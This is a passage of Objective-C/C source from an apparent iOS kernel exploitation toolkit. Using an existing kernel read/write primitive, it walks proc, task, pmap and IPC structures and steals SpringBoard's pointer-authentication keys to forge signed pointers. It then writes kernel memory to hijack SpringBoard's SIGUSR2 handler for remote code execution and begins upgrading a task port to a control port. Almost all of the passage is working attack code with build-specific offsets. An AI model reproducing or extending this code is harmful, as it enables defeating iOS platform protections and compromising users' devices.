    passed = memcmp(aliasBytes, localBytes, sizeof(aliasBytes)) == 0;
    RCLog(logger,
        @"RC DUO PMAP_EXACT result=%@ map_pmap=0x%x pmap_tte=0x%x pmap_ttep=0x%x pmap_attr=0x%x self_pmap=0x%016llx target_pmap=0x%016llx papt_delta=0x%016llx va=0x%016llx pa=0x%016llx alias=0x%016llx l1e=0x%016llx l2e=0x%016llx l3e=0x%016llx code_match=%d writes=0",
        passed ? @"PASS" : @"FAIL", o->vm_map_pmap, o->pmap_tte,
        o->pmap_ttep, o->pmap_pt_attr, selfPmap, targetPmap,
        targetDelta, targetVA, targetPhysical, targetAlias,
        entries[0], entries[1], entries[2], passed);
    if (!passed) operationError = RCError(180,
        @"exact pmap alias bytes did not match shared-cache code");

cleanup:
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                @"exact pmap alias bulk cleanup failed");
        }
    }
    RCLog(logger,
        @"RC DUO PMAP_EXACT_SUMMARY result=%@ elapsed_ms=%.3f writes=0 error=%@",
        passed ? @"PASS" : @"FAIL",
        (CFAbsoluteTimeGetCurrent() - started) * 1000.0,
        operationError.localizedDescription ?: @"none");
    if (!passed && error) *error = operationError ?: RCError(181,
        @"exact pmap alias probe failed");
    return passed;
#endif
}

BOOL krw_duo_pmap_alias_probe(krw_log_block_t logger, NSError **error) {
    return RCPmapAliasExactProbe(logger, error);
#if 0
    /*
     * Retired after the 2026-12-11 panic.  This code followed every
     * pointer-shaped vm_map field and could dereference an unrelated live
     * object.  Keep it excluded from the binary; vm_map->pmap is known to be
     * exactly +0x58 on 24A94425, but the physical-aperture path is no longer
     * part of the Gravity bootstrap.
     */
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(175,
            @"pmap alias probe requires exact Duo KRW");
        return NO;
    }
    enum {
        RCPmapScanBytes = 0x180,
        RCPageShift = 14,
    };
    const uint64_t pageMask = (UINT64_C(1) << RCPageShift) - 1;
    const uint64_t tableAddressMask = UINT64_C(0x0000ffffffffc000);
    const unsigned levelShifts[] = {36, 25, 14};
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, passed = NO;
    uint64_t selfProc = 0, targetProc = 0;
    uint64_t selfMap = 0, targetMap = 0;
    uint64_t selectedSelfPmap = 0, selectedTargetPmap = 0;
    uint64_t selectedSelfTTE = 0, selectedTargetTTE = 0;
    uint64_t selectedSelfTTEP = 0, selectedTargetTTEP = 0;
    uint32_t selectedMapPmapOffset = UINT32_MAX;
    unsigned candidates = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"pmap alias bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0 ||
        !RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) {
        if (!operationError) operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"pmap alias target name") ||
        strcmp(targetName, "SpringBoard") != 0 ||
        !RCReadPointer(selfProc + o->proc_task + o->task_map, &selfMap,
                       &operationError, @"pmap alias self map") ||
        !RCReadPointer(targetProc + o->proc_task + o->task_map, &targetMap,
                       &operationError, @"pmap alias target map")) {
        if (!operationError) operationError = RCError(40,
            @"pmap alias target was not SpringBoard");
        goto cleanup;
    }

    for (uint32_t offset = 0; offset < RCPmapScanBytes; offset += 8) {
        uint64_t rawSelf = 0, rawTarget = 0;
        if (!RCRead64(selfMap + offset, &rawSelf, NULL,
                      @"pmap alias self map candidate") ||
            !RCRead64(targetMap + offset, &rawTarget, NULL,
                      @"pmap alias target map candidate")) {
            continue;
        }
        uint64_t selfPmap = RCPointerForAccess(rawSelf);
        uint64_t targetPmap = RCPointerForAccess(rawTarget);
        if (!RCIsKernelPointer(selfPmap) ||
            !RCIsKernelPointer(targetPmap) || selfPmap == targetPmap) {
            continue;
        }
        RCLog(logger,
            @"RC DUO PMAP map_pointer offset=0x%x self=0x%016llx target=0x%016llx",
            offset, selfPmap, targetPmap);
        uint64_t selfTTE = 0, targetTTE = 0;
        uint64_t selfTTEP = 0, targetTTEP = 0;
        uint64_t selfMin = 0, targetMin = 0;
        uint64_t selfMax = 0, targetMax = 0;
        uint64_t selfAttribute = 0, targetAttribute = 0;
        if (!RCReadPointer(selfPmap, &selfTTE, NULL,
                           @"pmap alias self tte") ||
            !RCReadPointer(targetPmap, &targetTTE, NULL,
                           @"pmap alias target tte") ||
            !RCRead64(selfPmap + 8, &selfTTEP, NULL,
                      @"pmap alias self ttep") ||
            !RCRead64(targetPmap + 8, &targetTTEP, NULL,
                      @"pmap alias target ttep") ||
            !RCRead64(selfPmap + 0x10, &selfMin, NULL,
                      @"pmap alias self min") ||
            !RCRead64(targetPmap + 0x10, &targetMin, NULL,
                      @"pmap alias target min") ||
            !RCRead64(selfPmap + 0x18, &selfMax, NULL,
                      @"pmap alias self max") ||
            !RCRead64(targetPmap + 0x18, &targetMax, NULL,
                      @"pmap alias target max") ||
            !RCRead64(selfPmap + 0x20, &selfAttribute, NULL,
                      @"pmap alias self attribute") ||
            !RCRead64(targetPmap + 0x20, &targetAttribute, NULL,
                      @"pmap alias target attribute")) {
            continue;
        }
        uint64_t selfAttributePointer = RCPointerForAccess(selfAttribute);
        uint64_t targetAttributePointer = RCPointerForAccess(targetAttribute);
        BOOL shapeMatches = selfMin == targetMin && selfMax == targetMax &&
            selfMin < selfMax && selfMax >= UINT64_C(0x300000000) &&
            selfMax <= UINT64_C(0x1000000000000) &&
            selfTTEP && targetTTEP &&
            (selfTTEP & UINT64_C(0xfff)) == 0 &&
            (targetTTEP & UINT64_C(0xfff)) == 0 &&
            selfTTEP < UINT64_C(0x0010000000000000) &&
            targetTTEP < UINT64_C(0x0010000000000000);
        RCLog(logger,
            @"RC DUO PMAP object_shape offset=0x%x self_tte=0x%016llx target_tte=0x%016llx self_ttep=0x%016llx target_ttep=0x%016llx self_min=0x%016llx target_min=0x%016llx self_max=0x%016llx target_max=0x%016llx self_attr=0x%016llx target_attr=0x%016llx match=%d",
            offset, selfTTE, targetTTE, selfTTEP, targetTTEP,
            selfMin, targetMin, selfMax, targetMax,
            selfAttributePointer, targetAttributePointer, shapeMatches);
        if (!shapeMatches) continue;
        ++candidates;
        selectedMapPmapOffset = offset;
        selectedSelfPmap = selfPmap;
        selectedTargetPmap = targetPmap;
        selectedSelfTTE = selfTTE;
        selectedTargetTTE = targetTTE;
        selectedSelfTTEP = selfTTEP;
        selectedTargetTTEP = targetTTEP;
        RCLog(logger,
            @"RC DUO PMAP candidate=0x%x self_pmap=0x%016llx target_pmap=0x%016llx self_tte=0x%016llx target_tte=0x%016llx self_ttep=0x%016llx target_ttep=0x%016llx min=0x%016llx max=0x%016llx",
            offset, selfPmap, targetPmap, selfTTE, targetTTE,
            selfTTEP, targetTTEP, selfMin, selfMax);
    }
    if (candidates != 1) {
        operationError = RCError(176, [NSString stringWithFormat:
            @"pmap layout discovery found %u candidates", candidates]);
        goto cleanup;
    }
    uint64_t selfDelta = selectedSelfTTE - selectedSelfTTEP;
    uint64_t targetDelta = selectedTargetTTE - selectedTargetTTEP;
    if (selfDelta != targetDelta || !RCIsKernelPointer(targetDelta)) {
        operationError = RCError(177, [NSString stringWithFormat:
            @"pmap PAPT delta mismatch self=0x%016llx target=0x%016llx",
            selfDelta, targetDelta]);
        goto cleanup;
    }

    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    intptr_t localSlide = 0;
    uint32_t targetSlide = 0;
    uint64_t localGetpid =
        (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    if (!localGetpid ||
        !RCDyldSlideForAddress(getpidSymbol, &localSlide) ||
        localSlide < 0 || (uint64_t)localSlide > UINT32_MAX ||
        !RCRead32(targetProc + o->proc_task + o->task_shared_region_slide,
                  &targetSlide, &operationError,
                  @"pmap alias target shared-cache slide")) {
        if (!operationError) operationError = RCError(178,
            @"pmap alias getpid resolution failed");
        goto cleanup;
    }
    uint64_t targetVA = localGetpid - (uint64_t)localSlide + targetSlide;
    uint64_t table = selectedTargetTTE;
    uint64_t entries[3] = {0};
    uint64_t entryAddresses[3] = {0};
    for (unsigned level = 0; level < 3; ++level) {
        uint64_t index = (targetVA >> levelShifts[level]) & 0x7ff;
        entryAddresses[level] = table + index * sizeof(uint64_t);
        if (!RCRead64(entryAddresses[level], &entries[level],
                      &operationError,
                      @"pmap alias translation entry")) goto cleanup;
        if ((entries[level] & 3) != 3) {
            operationError = RCError(179, [NSString stringWithFormat:
                @"pmap alias invalid L%u entry 0x%016llx",
                level + 1, entries[level]]);
            goto cleanup;
        }
        if (level < 2) {
            uint64_t nextPhysical = entries[level] & tableAddressMask;
            table = nextPhysical + targetDelta;
            if (!RCIsKernelPointer(table)) {
                operationError = RCError(179,
                    @"pmap alias child table was not in the PAPT");
                goto cleanup;
            }
        }
    }
    uint64_t targetPhysical = (entries[2] & tableAddressMask) |
        (targetVA & pageMask);
    uint64_t targetAlias = targetPhysical + targetDelta;
    uint8_t aliasBytes[16] = {0};
    uint8_t localBytes[16] = {0};
    memcpy(localBytes, getpidSymbol, sizeof(localBytes));
    if (!RCRead(targetAlias, aliasBytes, sizeof(aliasBytes),
                &operationError, @"pmap alias target code")) goto cleanup;
    passed = memcmp(aliasBytes, localBytes, sizeof(aliasBytes)) == 0;
    RCLog(logger,
        @"RC DUO PMAP result=%@ map_pmap=0x%x pmap_tte=0x0 pmap_ttep=0x8 pmap_min=0x10 pmap_max=0x18 papt_delta=0x%016llx va=0x%016llx pa=0x%016llx alias=0x%016llx l1e=0x%016llx l2e=0x%016llx l3e=0x%016llx code_match=%d writes=0",
        passed ? @"PASS" : @"FAIL", selectedMapPmapOffset, targetDelta,
        targetVA, targetPhysical, targetAlias,
        entries[0], entries[1], entries[2], passed);
    if (!passed) operationError = RCError(180,
        @"pmap alias bytes did not match local shared-cache code");

cleanup:
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                @"pmap alias bulk cleanup failed");
        }
    }
    if (!passed && error) *error = operationError ?: RCError(181,
        @"pmap alias probe failed");
    return passed;
#endif
}

/*
 * A failed signal handler can make every cached proc/thread pointer stale.
 * The old park probe polled thread->machine.user_state after delivery; when
 * SpringBoard rejected the handler and restarted, that read crossed the
 * freed thread's new MTE tag and panicked the kernel.  This proof deliberately
 * has no target read after arming.  Before the first write it verifies the
 * live PACIA0 signal-pointer convention locally and forces the signer through
 * a stop/resume so the sampled target key is loaded by a context switch.
 */
BOOL krw_duo_signal_call_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(150,
            @"signal call probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 5,
        RCSignalDeliveryWindowSeconds = 12,
    };
    const int callSignal = SIGUSR2;
    const uint32_t callBit = UINT32_C(1) << (callSignal - 1);
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, localActionInstalled = NO;
    BOOL armed = NO, safeToRestore = NO, restored = NO, passed = NO;
    struct sigaction oldLocalAction = {0};
    RCDuoPACSigner signer;
    RCInitializePACSigner(&signer);
    BOOL signerPrepared = NO;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t trampoline = 0, getpidPC = 0;
    uint64_t targetTrampoline = 0, targetGetpidPC = 0;
    intptr_t getpidSlide = 0, trampolineSlide = 0;
    uint32_t selfSharedCacheSlide = 0, targetSharedCacheSlide = 0;
    uint64_t localHandler = 0, localCanonical = 0;
    uint64_t targetSignedLocal = 0, signedGetpid = 0;
    RCDuoProcBSDInfo initialIdentity = {0};
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    unsigned writtenFields = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal call bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    int initialIdentityError = 0;
    if (!RCReadProcessIdentity(targetPID, &initialIdentity,
                               &initialIdentityError) ||
        !RCProcessIdentityIsLiveSpringBoard(&initialIdentity, NULL)) {
        operationError = RCError(159, [NSString stringWithFormat:
            @"target PID was not live SpringBoard before arm: errno=%d status=%u flags=0x%x name=%@",
            initialIdentityError, initialIdentity.status,
            initialIdentity.flags, RCProcessIdentityName(&initialIdentity)]);
        goto cleanup;
    }
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal call target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"signal call target was not SpringBoard");
        goto cleanup;
    }
    if (!RCReadPointer(targetTask + o->task_threads, &targetThread,
                       &operationError, @"signal call first thread") ||
        !RCRead64(targetThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"signal call target ROP key") ||
        !RCRead64(targetThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"signal call target JOP key") ||
        (targetRopKey | targetJopKey) == 0) {
        if (!operationError) operationError = RCError(151,
            @"signal call target keys were invalid");
        goto cleanup;
    }
    uint64_t targetSigacts = targetProc + o->proc_sigacts;

    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(callSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"signal call local sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t selfSigacts = selfProc + o->proc_sigacts;
    uint64_t storedTrampoline = 0;
    if (!RCRead64(selfSigacts + callSignal * sizeof(uint64_t),
                  &localHandler, &operationError,
                  @"signal call local handler") ||
        !RCRead64(selfSigacts +
                      RCSignalTrampolineOffset +
                      callSignal * sizeof(uint64_t),
                  &storedTrampoline, &operationError,
                  @"signal call local trampoline")) goto cleanup;
    trampoline = storedTrampoline & kDuoUserVAMask;
    localCanonical =
        (uint64_t)(uintptr_t)RCDuoSignalProbeHandler & kDuoUserVAMask;
    uint64_t expectedLocalHandler = RCLocalPACIA(localCanonical, 0);
    if (!trampoline || localHandler != expectedLocalHandler) {
        operationError = RCError(153,
            [NSString stringWithFormat:
                @"signal call local PACIA0 convention mismatch: stored=0x%016llx expected=0x%016llx trampoline=0x%016llx",
                localHandler, expectedLocalHandler, trampoline]);
        goto cleanup;
    }
    if (sigaction(callSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"signal call local sigaction restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    getpidPC = (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    if (!getpidPC ||
        !RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        !RCDyldSlideForAddress((const void *)(uintptr_t)trampoline,
                               &trampolineSlide) ||
        getpidSlide != trampolineSlide || getpidSlide < 0 ||
        (uint64_t)getpidSlide > UINT32_MAX) {
        operationError = RCError(154,
            @"signal call could not resolve one shared-cache slide");
        goto cleanup;
    }
    if (!RCRead32(selfTask + o->task_shared_region_slide,
                  &selfSharedCacheSlide, &operationError,
                  @"signal call self shared-cache slide") ||
        !RCRead32(targetTask + o->task_shared_region_slide,
                  &targetSharedCacheSlide, &operationError,
                  @"signal call target shared-cache slide")) {
        goto cleanup;
    }
    if (selfSharedCacheSlide != (uint32_t)getpidSlide ||
        targetSharedCacheSlide == UINT32_MAX ||
        (targetSharedCacheSlide & 0x3fff) != 0) {
        operationError = RCError(154, [NSString stringWithFormat:
            @"shared-cache slide validation failed: dyld=0x%08llx self=0x%08x target=0x%08x",
            (uint64_t)getpidSlide, selfSharedCacheSlide,
            targetSharedCacheSlide]);
        goto cleanup;
    }
    targetGetpidPC = getpidPC - (uint64_t)getpidSlide +
        targetSharedCacheSlide;
    targetTrampoline = trampoline - (uint64_t)trampolineSlide +
        targetSharedCacheSlide;
    if (!targetGetpidPC || targetGetpidPC > kDuoUserVAMask ||
        !targetTrampoline || targetTrampoline > kDuoUserVAMask) {
        operationError = RCError(154,
            @"translated target shared-cache addresses were invalid");
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &signer, &operationError)) goto cleanup;
    signerPrepared = YES;
    if (!RCExecutePACSigner(&signer,
                            localCanonical, 0, targetGetpidPC, 0,
                            &targetSignedLocal, &signedGetpid,
                            &operationError)) goto cleanup;
    uint64_t locallySignedGetpid = RCLocalPACIA(targetGetpidPC, 0);
    if (signedGetpid == locallySignedGetpid) {
        operationError = RCError(155, [NSString stringWithFormat:
            @"target PAC signer retained the local key: local=0x%016llx target=0x%016llx",
            locallySignedGetpid, signedGetpid]);
        goto cleanup;
    }
    RCDestroyPACSigner(&signer);
    signerPrepared = NO;

    fieldAddress[0] = targetSigacts + callSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + RCSignalTrampolineOffset +
        callSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + RCSignalCatchMaskOffset +
        (callSignal & ~1) * sizeof(uint32_t);
    fieldAddress[3] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[4] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"signal call field %u", index])) goto cleanup;
    }
    if (originalField[0] || originalField[1] ||
        (originalField[3] & ((uint64_t)callBit << 32)) != 0 ||
        ((uint32_t)originalField[4] & callBit) != 0) {
        operationError = RCError(156,
            @"SpringBoard SIGUSR2 state was not unused");
        goto cleanup;
    }
    armedField[0] = signedGetpid;
    armedField[1] = targetTrampoline;
    armedField[2] = originalField[2];
    if (callSignal & 1)
        armedField[2] &= UINT64_C(0x00000000ffffffff);
    else
        armedField[2] &= UINT64_C(0xffffffff00000000);
    armedField[3] = originalField[3] &
        ~((uint64_t)callBit << 32);
    armedField[4] = originalField[4] | callBit;

    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"signal call arm field %u", index])) {
            goto cleanup;
        }
        writtenFields = index + 1;
    }
    armed = YES;
    RCLog(logger,
        @"RC DUO SIGNAL_CALL armed=1 pid=%d signal=%d window_s=%d local_pacia0=1 target_key_distinct=1 local_slide=0x%08x target_slide=0x%08x handler=0x%016llx trampoline=0x%016llx",
        targetPID, callSignal, RCSignalDeliveryWindowSeconds,
        selfSharedCacheSlide, targetSharedCacheSlide, signedGetpid,
        targetTrampoline);

    /* Host sends SIGUSR2 during this window.  No target address is touched. */
    sleep(RCSignalDeliveryWindowSeconds);

    RCDuoProcBSDInfo finalIdentity = {0};
    int finalIdentityError = 0;
    BOOL finalIdentityRead = RCReadProcessIdentity(
        targetPID, &finalIdentity, &finalIdentityError);
    BOOL targetStillSame = finalIdentityRead &&
        RCProcessIdentityIsLiveSpringBoard(&finalIdentity,
                                           &initialIdentity);
    if (!targetStillSame) {
        RCLog(logger,
            @"RC DUO SIGNAL_CALL target_gone=1 pid=%d procinfo=%d errno=%d status=%u flags=0x%x name=%@ stale_restore_skipped=1",
            targetPID, finalIdentityRead, finalIdentityError,
            finalIdentity.status, finalIdentity.flags,
            RCProcessIdentityName(&finalIdentity));
        writtenFields = 0;
        armed = NO;
        operationError = RCError(157,
            @"SpringBoard exited during the signal delivery window");
        goto cleanup;
    }
    safeToRestore = YES;
    for (int index = RCSignalFieldCount - 1; index >= 0; --index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], originalField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"signal call restore field %d",
                                       index])) goto cleanup;
    }
    writtenFields = 0;
    armed = NO;
    restored = YES;
    RCLog(logger,
        @"RC DUO SIGNAL_CALL restored=1 pid=%d same_identity=1 start=%llu.%06llu fields=%d",
        targetPID, finalIdentity.startSeconds,
        finalIdentity.startMicroseconds, RCSignalFieldCount);

cleanup:
    if (signerPrepared) RCDestroyPACSigner(&signer);
    if (localActionInstalled)
        (void)sigaction(callSignal, &oldLocalAction, NULL);
    if (writtenFields && (!armed || safeToRestore)) {
        BOOL rollbackComplete = YES;
        for (int index = (int)writtenFields - 1; index >= 0; --index) {
            if (!RCWriteSavedStateWord(fieldAddress[index],
                                       originalField[index], NULL,
                                       @"signal call rollback")) {
                rollbackComplete = NO;
            }
        }
        if (rollbackComplete) writtenFields = 0;
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus, [NSString stringWithFormat:
                @"signal call bulk cleanup failed: %@",
                krw_last_error().length ? krw_last_error() : @"unknown"]);
        }
    }
    passed = restored && writtenFields == 0 && !operationError;
    if (passed) RCLog(logger,
        @"RC DUO SIGNAL_CALL result=PASS pid=%d target_key_distinct=1 restored=1",
        targetPID);
    if (!passed && error) *error = operationError ?: RCError(158,
        @"signal call probe failed");
    return passed;
}

/* Mirror the exact ml_sign_thread_state chain at 0xfffffe000ab85858.
 * The raw PACGA encoding is `pacga x16, x16, x17`. The kernel sequence and
 * bytes were checked in the iPhone19,4 / 24A94425 full-fileset IDA database:
 * 0xfffffe000ab85868 11ec7cd3 through
 * 0xfffffe000ab858a4 019400f9. */
static uint64_t RCLocalPACGA(uint64_t value, uint64_t modifier) {
    uint64_t result = value;
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0x9ad13210\n"
        "mov %[value], x16\n"
        : [value] "+r"(result)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    return result;
}

static uint64_t RCComputeThreadStateJOPHash(
    const RCDuoJOPHashInputs *inputs) {
    uint64_t cpsr = inputs->cpsr;
    if ((cpsr & UINT64_C(0xc)) == 0)
        cpsr &= ~UINT64_C(0x20000000);

    uint64_t chain = RCLocalPACGA(
        (inputs->savedState << 4) | UINT64_C(2), inputs->pc);
    uint64_t binding = inputs->pc << 2;
    binding = (binding & ~UINT64_C(3)) | ((cpsr >> 2) & 3);
    binding = (binding << 3) | UINT64_C(2);

    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, cpsr);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, inputs->lr);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, inputs->x16);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    return RCLocalPACGA(chain, inputs->x17);
}

BOOL krw_duo_pac_self_test(uint64_t *signedValue, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(1,
            @"RemoteCall PAC self-test requires an exact supported x1 build");
        return NO;
    }
    uint64_t value = UINT64_C(0x401);
    uint64_t signedPointer = RCLocalPACIA(
        value, UINT64_C(0x7481000000000000));
    if (signedValue) *signedValue = signedPointer;
    if ((signedPointer & kDuoUserVAMask) == value &&
        signedPointer != value) return YES;
    if (error) *error = RCError(69, [NSString stringWithFormat:
        @"PACIA produced no signature in this process: 0x%016llx",
        signedPointer]);
    return NO;
}

BOOL krw_duo_port_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(1,
            @"RemoteCall port probe requires an exact supported x1 build");
        return NO;
    }
    if (!krw_is_ready()) {
        if (error) *error = RCError(2, @"KRW is not initialized");
        return NO;
    }
    KRWInfo info = krw_info();
    if (!(info.capabilities & KRWCapabilityArbitraryMappedRead)) {
        if (error) *error = RCError(3, @"mapped kernel read unavailable");
        return NO;
    }
    pid_t pid = RCTargetPIDFromArguments();
    if (pid < 0) {
        if (error) *error = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        return NO;
    }
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t proc = 0, thread = 0, rawPort = 0, rawKobject = 0;
    uint32_t bits = 0;
    if (!RCResolveProcByPID(pid, info.kernelSlide, &proc, error)) return NO;
    char name[17] = {0};
    if (!RCRead(proc + o->proc_name, name, sizeof(name) - 1, error,
                @"target proc name")) return NO;
    if (strcmp(name, "SpringBoard") != 0) {
        if (error) *error = RCError(40,
            @"target PID does not resolve to SpringBoard");
        return NO;
    }
    uint64_t task = proc + o->proc_task;
    if (!RCReadPointer(task + o->task_threads, &thread, error,
                       @"target first thread") ||
        !RCRead64(thread + o->thread_control_port, &rawPort, error,
                  @"target thread control port")) return NO;
    if (!rawPort) {
        if (error) *error = RCError(70,
            @"target first thread has no control port");
        return NO;
    }
    uint64_t port = RCPointerForAccess(rawPort);
    if (!RCIsKernelPointer(port) ||
        !RCRead32(port, &bits, error, @"target port io_bits") ||
        !RCRead64(port + o->ipc_port_kobject, &rawKobject, error,
                  @"target port ip_kobject")) return NO;
    uint64_t kobject = RCPointerForAccess(rawKobject);
    RCLog(logger,
          @"RC DUO PORT_PROBE pid=%d thread=0x%016llx port=0x%016llx bits=0x%08x kobject=0x%016llx",
          pid, thread, port, bits, kobject);
    if ((bits & 0xffU) != 13 || !(bits & 0x700U) ||
        kobject != thread) {
        if (error) *error = RCError(71,
            @"target thread control port did not match its kernel object");
        return NO;
    }
    return YES;
}

static BOOL RCReadPortEntry(uint64_t task, mach_port_t name,
                            uint64_t *entryOut, uint64_t *rawPortOut,
                            NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t space = 0, rawTable = 0;
    if (!MACH_PORT_VALID(name) ||
        !RCReadPointer(task + o->task_itk_space, &space, error,
                       @"task.itk_space") ||
        !RCRead64(space + o->ipc_space_table, &rawTable, error,
                  @"ipc_space.is_table")) return NO;
    uint64_t table = RCDecodeSMRPointer(rawTable);
    if (!RCIsKernelPointer(table)) {
        if (error) *error = RCError(28, @"invalid decoded IPC table");
        return NO;
    }
    uint64_t entry = table + ((uint64_t)name >> 8) * o->ipc_entry_size;
    uint32_t bits = 0;
    uint64_t rawPort = 0;
    if (!RCRead64(entry + o->ipc_entry_object, &rawPort, error,
                  @"ipc_entry.ie_object") ||
        !RCRead32(entry + 8, &bits, error, @"ipc_entry.ie_bits")) {
        return NO;
    }
    if (!(bits & UINT32_C(0x10000)) ||
        !RCIsKernelPointer(RCPointerForAccess(rawPort))) {
        if (error) *error = RCError(72,
            @"IPC entry was not a live send right to a kernel port");
        return NO;
    }
    *entryOut = entry;
    *rawPortOut = rawPort;
    return YES;
}

static BOOL RCUpgradeTaskPortToControl(
    uint64_t selfTask, uint64_t targetTask, mach_port_t targetName,
    uint64_t *wordAddressOut, uint64_t *originalWordOut,
    BOOL *mutatedOut, krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (wordAddressOut) *wordAddressOut = 0;
    if (originalWordOut) *originalWordOut = 0;
    if (mutatedOut) *mutatedOut = NO;

    uint64_t selfEntry = 0, targetEntry = 0;
    uint64_t rawSelfPort = 0, rawTargetPort = 0;
    uint64_t selfWord = 0, targetWord = 0;
    uint64_t rawSelfKobject = 0, rawTargetKobject = 0;
    NSError *operationError = nil;
    if (!RCReadSessionBegin(&operationError,
                            @"task-port type snapshot")) {
        if (error) *error = operationError;
        return NO;
    }
    BOOL readOK =
        RCReadPortEntry(selfTask, mach_task_self(), &selfEntry,
                        &rawSelfPort, &operationError) &&
        RCReadPortEntry(selfTask, targetName, &targetEntry,
                        &rawTargetPort, &operationError);
    uint64_t selfPort = RCPointerForAccess(rawSelfPort);
    uint64_t targetPort = RCPointerForAccess(rawTargetPort);
    if (readOK) {
        readOK = RCIsKernelPointer(selfPort) &&
            RCIsKernelPointer(targetPort) && !(selfPort & 7) &&
            !(targetPort & 7);
        if (!readOK) {
            operationError = RCError(122,
                @"task-port snapshot contained an invalid port object");
        }
    }
    if (readOK) {
        readOK =
